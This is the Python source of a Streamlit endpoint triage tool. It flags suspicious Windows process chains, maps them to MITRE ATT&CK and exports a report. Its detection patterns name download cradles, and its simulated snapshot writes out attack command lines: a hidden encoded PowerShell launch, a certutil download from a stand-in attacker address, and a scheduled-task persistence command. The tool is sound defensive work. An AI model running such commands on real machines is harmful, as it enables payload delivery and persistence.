"""EDR endpoint triage and process analyzer. Run: streamlit run EDR_app.py"""
import html
import ipaddress
import re
import socket
import sys
from datetime import datetime, timezone

import pandas as pd
import plotly.express as px
import psutil
import streamlit as st

OFFICE = {"winword.exe", "excel.exe", "powerpnt.exe", "outlook.exe"}
LOLBINS = {
    "powershell.exe": "T1059.001", "pwsh.exe": "T1059.001", "cmd.exe": "T1059.003",
    "wscript.exe": "T1059.005", "cscript.exe": "T1059.005", "mshta.exe": "T1218.005",
    "rundll32.exe": "T1218.011", "regsvr32.exe": "T1218.010", "certutil.exe": "T1105",
    "bitsadmin.exe": "T1197", "wmic.exe": "T1047", "schtasks.exe": "T1053.005",
}
MITRE = {
    "T1027": "Obfuscated Files or Information", "T1036": "Masquerading",
    "T1047": "Windows Management Instrumentation", "T1053.005": "Scheduled Task",
    "T1059.001": "PowerShell", "T1059.003": "Windows Command Shell", "T1059.005": "Visual Basic",
    "T1071": "Application Layer Protocol", "T1105": "Ingress Tool Transfer", "T1197": "BITS Jobs",
    "T1204.002": "User Execution: Malicious File", "T1218.005": "Mshta",
    "T1218.010": "Regsvr32", "T1218.011": "Rundll32",
}
BAD_ARGS = re.compile(r"downloadstring|downloadfile|\biex\b|invoke-expression|-w(indowstyle)?\s+hidden|urlcache|-decode|"
                      r"/transfer|https?://|/create|javascript:|vbscript:|process\s+call\s+create", re.I)
ENCODED = re.compile(r"""\s[-/]e(c|n\w*)?\s+["']?[A-Za-z0-9+/=]{16,}|frombase64""", re.I)
TEMP = re.compile(r"[\\/](temp|tmp|appdata)[\\/]|%(temp|tmp|appdata|localappdata)%", re.I)


def is_external(ip):
    addr = ipaddress.ip_address(ip.split("%")[0])
    # 203.0.113.0/24 is a documentation range, used as the fake attacker in the demo
    return addr.is_global or ip.startswith("203.0.113.")


def now():
    return datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M UTC")


def scan_live():
    procs, remotes, notes, blind, no_net, when = [], {}, [], 0, False, now()
    try:
        for c in psutil.net_connections("inet"):
            if c.raddr and c.pid:
                remotes.setdefault(c.pid, []).append((c.raddr.ip, c.raddr.port))
    except psutil.AccessDenied:
        no_net = True
        notes.append("Network connections need admin/root on this OS, so none are shown.")
    for p in psutil.process_iter(["pid", "ppid", "name", "exe", "cmdline", "username", "create_time"]):
        i = p.info
        blind += i["exe"] is None or i["cmdline"] is None
        procs.append({"pid": i["pid"], "ppid": i["ppid"], "name": i["name"] or "?", "path": i["exe"] or "",
                      "cmd": " ".join(i["cmdline"] or []), "user": i["username"] or "?",
                      "start": i["create_time"] or 0, "conns": remotes.get(i["pid"], [])})
    if blind:
        notes.append(f"Details of {blind} processes are hidden, so attacks there are missed. Run as admin/root.")
    if sys.platform != "win32":
        notes.append("Detection rules are made for Windows. A LOW rating on this OS means very little.")
    return {"host": socket.gethostname(), "source": "Live scan", "procs": procs, "note": " ".join(notes),
            "no_net": no_net, "time": when}


def simulated():
    sys32, user = r"C:\Windows\System32", r"C:\Users\jdoe\AppData"
    ps = sys32 + r"\WindowsPowerShell\v1.0\powershell.exe"
    office = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"
    rows = [
        (4, 0, "System", "", "", []),
        (600, 4, "services.exe", sys32 + r"\services.exe", "services.exe", []),
        (900, 600, "svchost.exe", sys32 + r"\svchost.exe", "svchost.exe -k netsvcs", [("10.0.0.5", 445)]),
        (3000, 4, "explorer.exe", r"C:\Windows\explorer.exe", "explorer.exe", []),
        (3100, 3000, "chrome.exe", r"C:\Program Files\Google\Chrome\Application\chrome.exe", "chrome.exe", [("8.8.8.8", 443)]),
        (4200, 3000, "WINWORD.EXE", office, "WINWORD.EXE /n Invoice_Q4.docm", []),
        (5300, 4200, "powershell.exe", ps, "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA", [("203.0.113.66", 443)]),
        (5400, 5300, "certutil.exe", sys32 + r"\certutil.exe", r"certutil.exe -urlcache -f http://203.0.113.66/u.exe %TEMP%\u.exe", [("203.0.113.66", 80)]),
        (5500, 5300, "updater.exe", user + r"\Local\Temp\updater.exe", "updater.exe", [("203.0.113.66", 8443)]),
        (5600, 5500, "schtasks.exe", sys32 + r"\schtasks.exe", r"schtasks.exe /create /sc onlogon /tn Upd /tr %TEMP%\updater.exe", []),
    ]
    keys = ("pid", "ppid", "name", "path", "cmd", "conns")
    procs = [dict(zip(keys, r), user=r"CORP\jdoe", start=n) for n, r in enumerate(rows)]
    return {"host": "WIN-FIN-07", "source": "Simulated attack", "procs": procs, "note": "", "no_net": False, "time": now()}


def analyze(procs):
    by_pid = {p["pid"]: p for p in procs}
    for p in procs:
        parent = by_pid.get(p["ppid"])
        # Windows reuses PIDs: a "parent" younger than its child is not the real parent
        p["parent"] = parent if parent and parent is not p and parent["start"] <= p["start"] else None
    findings = []
    for p in procs:
        name, pname = p["name"].lower(), (p["parent"] or {}).get("name", "").lower()
        external = [f"{ip}:{port}" for ip, port in p["conns"] if is_external(ip)]
        hits, high = {}, False
        if name in LOLBINS and pname in OFFICE:
            hits.update({"T1204.002": f"{pname} spawned {name}", LOLBINS[name]: "Started by Office"})
            high = True
        encoded = name in ("powershell.exe", "pwsh.exe") and ENCODED.search(p["cmd"])
        if name in LOLBINS and (encoded or external or BAD_ARGS.search(p["cmd"]) or TEMP.search(f'{p["path"]} {p["cmd"]}')):
            hits.setdefault(LOLBINS[name], "Suspicious LOLBin use")
        if encoded:
            hits["T1027"] = "Encoded command"
            high = True
        if TEMP.search(p["path"]):
            hits["T1036"] = "Runs from Temp/AppData"
        if hits and external:
            # normal apps (Teams, Slack) live in AppData and go online, so that pair alone stays Medium
            high = high or set(hits) != {"T1036"} or "\\temp\\" in p["path"].lower()
            hits["T1071"] = "External connection"
        if hits:
            findings.append({"severity": "High" if high else "Medium", "pid": p["pid"], "process": p["name"],
                             "parent": pname, "reasons": "; ".join(hits.values()), "mitre": ", ".join(hits),
                             "remote": ", ".join(external), "path": p["path"], "cmdline": p["cmd"]})
    findings.sort(key=lambda f: (f["severity"] != "High", f["pid"]))
    flagged = {f["pid"] for f in findings}
    starts = set()
    for p in procs:
        if p["pid"] in flagged and p["parent"] and (p["parent"]["pid"] in flagged or p["parent"]["name"].lower() in OFFICE):
            seen = {p["pid"]}
            while p["parent"] and p["parent"]["pid"] in flagged - seen:
                p = p["parent"]
                seen.add(p["pid"])
            starts.add(p["pid"])
    chains = len(starts)
    external = sum(is_external(ip) for p in procs for ip, _ in p["conns"])
    high = [f for f in findings if f["severity"] == "High"]
    risk = "CRITICAL" if any(f["remote"] for f in high) else "HIGH" if high else "MEDIUM" if findings else "LOW"
    return findings, chains, external, risk


def tree_chart(procs, findings, kind):
    sev = {f["pid"]: f["severity"] for f in findings}
    df = pd.DataFrame([{"id": str(p["pid"]), "parent": str(p["parent"]["pid"]) if p["parent"] else "",
                        "label": html.escape(f'{p["name"]} ({p["pid"]})'), "cmd": html.escape(p["cmd"][:150]),
                        "severity": sev.get(p["pid"], "Normal")} for p in procs])
    draw = px.treemap if kind == "Tree" else px.sunburst
    fig = draw(df, ids="id", parents="parent", names="label", color="severity", hover_data={"cmd": True, "id": False},
               color_discrete_map={"High": "#d62728", "Medium": "#e6850e", "Normal": "#34495e", "(?)": "#34495e"})
    fig.update_layout(template="plotly_dark", height=600, margin=dict(t=10, l=0, r=0, b=0))
    return fig


def report(snap, findings, chains, external, risk):
    def line(v):
        return " ".join(str(v).splitlines())  # one line each, so process text cannot close the code block
    lines = [f"# Host Triage Report: {re.sub(r'[^A-Za-z0-9_.-]', '_', snap['host'])}", "", f"- Scanned: {snap['time']}",
             f"- Source: {snap['source']}", f"- Risk: **{risk}**", f"- Processes: {len(snap['procs'])}",
             f"- Suspicious chains: {chains}", f"- External connections: {'n/a' if snap['no_net'] else external}"]
    if snap["note"]:
        lines.append(f"- Warning: {snap['note']}")
    lines += ["", "## Findings", ""]
    for f in findings:
        lines += ["```text"] + [f"{k}: {line(v)}" for k, v in f.items()] + ["```", ""]
    ids = sorted({t for f in findings for t in f["mitre"].split(", ")})
    lines += ["## MITRE ATT&CK", ""] + [f"- {t}: {MITRE[t]}" for t in ids] if findings else ["No detections."]
    return "\n".join(lines) + "\n"


def main():
    st.set_page_config(page_title="EDR Triage", page_icon="🛡️", layout="wide")
    st.title("🛡️ EDR Endpoint Triage")
    with st.sidebar:
        mode = st.radio("Mode", ["Load simulated attack snapshot", "Scan my live machine"])
        rescan = st.button("Rescan", width="stretch")
        chart = st.radio("Chart", ["Tree", "Sunburst"], horizontal=True)
    if rescan or st.session_state.get("mode") != mode:
        st.session_state.mode = mode
        st.session_state.snap = scan_live() if mode.startswith("Scan") else simulated()
    snap = st.session_state.snap
    findings, chains, external, risk = analyze(snap["procs"])
    st.caption(f"{snap['source']} · host {snap['host']}")
    if snap["note"]:
        st.warning(snap["note"])
    icon = {"CRITICAL": "🔴", "HIGH": "🟠", "MEDIUM": "🟡", "LOW": "🟢"}[risk]
    values = [("Total processes", len(snap["procs"])), ("Suspicious chains", chains),
              ("External connections", "n/a" if snap["no_net"] else external), ("Host risk", f"{icon} {risk}")]
    for col, (label, value) in zip(st.columns(4), values):
        col.metric(label, value, border=True)
    st.subheader("Process relationships")
    st.plotly_chart(tree_chart(snap["procs"], findings, chart), width="stretch", theme=None)
    st.subheader("Flagged processes")
    if findings:
        st.dataframe(pd.DataFrame(findings), hide_index=True, width="stretch")
        st.caption("MITRE ATT&CK: " + " · ".join(
            f"{t} {MITRE[t]}" for t in sorted({t for f in findings for t in f["mitre"].split(", ")})))
    else:
        st.success("No detections. This is heuristic triage, not proof the host is clean.")
    st.download_button("Download triage report (.md)", report(snap, findings, chains, external, risk),
                       f"triage_report_{snap['host']}.md", "text/markdown")


if __name__ == "__main__":
    main()
